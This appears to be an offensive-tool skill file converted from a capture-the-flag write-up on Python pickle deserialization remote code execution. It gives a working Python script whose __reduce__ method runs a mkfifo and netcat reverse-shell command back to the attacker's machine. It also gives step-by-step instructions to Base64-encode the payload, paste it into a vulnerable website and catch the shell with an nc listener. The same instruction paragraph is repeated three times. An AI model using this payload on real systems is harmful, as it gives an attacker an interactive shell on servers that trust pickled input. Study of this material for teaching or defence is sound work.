---
id: challenge-python-pickle-rce-31a426
name: python pickle rce
description: Below is the Python script (mypickle.py) to generate the payload to reverse shell. Now run this script to generate the Base64 payload. Copy the ourput base64 string and paste it to where the payload affects in website. Before reloading the web page, start a listener in local machine. Then reload the page. We should get a shell in local terminal.
category: pwn
triggers: [python pickle rce, general, unknown, python, pickle, rce]
tools: [netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-115de750c50c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# python pickle rce

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-115de750c50c.json` (`TECH-637DBBCBB029F6EE`)
**Source validation:** `imported`

## When to use

- python pickle rce
- general
- Unknown

## Steps

### 1. Exploitation

Below is the Python script (mypickle.py) to generate the payload to reverse shell. Now run this script to generate the Base64 payload. Copy the ourput base64 string and paste it to where the payload affects in website. Before reloading the web page, start a listener in local machine. Then reload the page. We should get a shell in local terminal.

```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        cmd = ('rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {target_ip} 4444 > /tmp/f')
        return os.system, (cmd,)

if __name__ == '__main__':
    pickled = pickle.dumps(RCE())
    print(base64.b64encode(pickled))
    # or
    print(base64.urlsafe_b64encode(pickled))
```

### 2. Exploitation (command 2)

Below is the Python script (mypickle.py) to generate the payload to reverse shell. Now run this script to generate the Base64 payload. Copy the ourput base64 string and paste it to where the payload affects in website. Before reloading the web page, start a listener in local machine. Then reload the page. We should get a shell in local terminal.

```bash
python3 mypickle.py
```

### 3. Exploitation (command 3)

Below is the Python script (mypickle.py) to generate the payload to reverse shell. Now run this script to generate the Base64 payload. Copy the ourput base64 string and paste it to where the payload affects in website. Before reloading the web page, start a listener in local machine. Then reload the page. We should get a shell in local terminal.

```bash
nc -lvnp 4444
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
